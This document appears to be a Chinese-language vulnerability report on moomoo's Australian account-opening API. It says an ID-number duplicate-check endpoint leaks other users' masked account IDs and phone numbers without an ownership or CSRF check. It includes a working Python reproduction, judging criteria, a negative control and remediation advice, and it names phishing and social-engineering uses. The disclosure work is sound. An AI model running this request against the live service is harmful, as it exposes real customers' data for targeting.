# moomoo AU 开户站 check-repeated-id-code —— 证件号 → 他人掩码 cid/手机号

## 漏洞本质
`GET /api/setup-common/check-repeated-id-code?id_code=<任意证件号>&id_type=4`
- 该接口本是开户流程里的「证件号是否已被使用」校验，但**不校验该证件号是否属于当前登录用户**，直接查库并回显记录归属账号的掩码信息；
- 鉴权只用 au 区域的登录 cookie（`au_cid` / `au_broker_web_sig`），**csrfToken 为空也返回 200**（US 的 POST 版无 Cookie/无 X-Csrf-Token 返回 403）；
- 返回数据形如 `{"cid":"151***750","cellphone":"+61-431***147"}`：cid 前3后3、手机号国家码+运营商段+后3位。

价值：把「证件号」这一强标识转成「平台账号 cid + 手机号片段」，可与已泄露证件号库联动确认受害者是否在该券商开户、补全手机号，用于后续撞库/社工/定向钓鱼。单条数据脱敏，故定 medium。

## 复现（2026-11-05 实测）
```python
import requests
s = requests.Session()
s.trust_env = False            # 必须直连，别走本机代理
s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0 Safari/537.36'
s.headers['X-Futu-Client-Type'] = '15'

# 0) 登录后 passport 的 cookie 罐（super_sig / p_login_uid / EGG_SESS）
# 1) AU setup-page SSO 换票，逐跳 allow_redirects=False 直到落地页
r = s.get('https://openaccount.au.moomoo.com/setup-page/index?lang=en-au', allow_redirects=False)
# 跟随 Location: passport.moomoo.com/?target=...&broker_id=1009&broker_id_sig=...
#           jump.moomoo.com/site/common-jump
#           openaccount.au.moomoo.com/setup-page/index?lang=en-us  -> 200, 约 78KB
# 落地后 cookie 中应有 au_cid=<自己的uid> 与 au_broker_web_sig=<签名>

# 2) 查询他人证件号（占位值）
h = {'Referer': 'https://openaccount.au.moomoo.com/setup-page/index?lang=en-us',
     'Origin':  'https://openaccount.au.moomoo.com'}
for idc in ('987654321', '123456789'):
    r = s.get('https://openaccount.au.moomoo.com/api/setup-common/check-repeated-id-code',
              params={'id_code': idc, 'id_type': 4}, headers=h)
    print(r.status_code, len(r.content), r.text)
# 200 84  {"code":0,"message":"成功","data":{"cid":"151***750","cellphone":"+61-431***147"}}
# 200 87  {"code":0,"message":"成功","data":{"cid":"151***510","cellphone":"+355-124*****038"}}
```

## 判据
1. HTTP 200 且 `code=0`；
2. `data.cid` 的掩码值 ≠ 自己的 cid（自己的 cid = cookie 里的 au_cid）→ 越权；
3. 换 id_code 后 cid/手机号随之变化 → 按值查库，不是固定响应；
4. 清空 csrfToken 仍 200 → 无 CSRF。

## 已证否
- 数组 / 逗号 / 重复参数 / 通配 / 前缀 —— 全部空数组或统一错误码，无法一次取多条（fact #39746）；
- 跨区 cookie 罐（sg/us）直接打 AU 接口 → `439` / `code:-12009`；必须先做 AU 换票。

## 阴性对照（同产品）
US 版 `POST https://openaccount.moomoo.com/api/setup/check-repeated-id-code`
无 Cookie、无 `X-Csrf-Token` → `403 {"code":500}`，说明 AU 的 GET 版是防护缺口而非通用设计。

## 证据文件
- `D:\Atrex\ARTEX\ARTEX\app\data\tasks\20\i39730\step1_base.json`
- `step2_au_sso.json`
- `step2_au_base.json`
- `step3_variants.json`

## 修复建议
- 服务端强制校验 id_code 与当前登录用户/申请单的归属关系，仅返回布尔值「已存在/不存在」，不回显 cid 与手机号片段；
- 增加 CSRF token 校验（与 US 站对齐），并对该接口做按账号+IP 的频率限制与审计告警。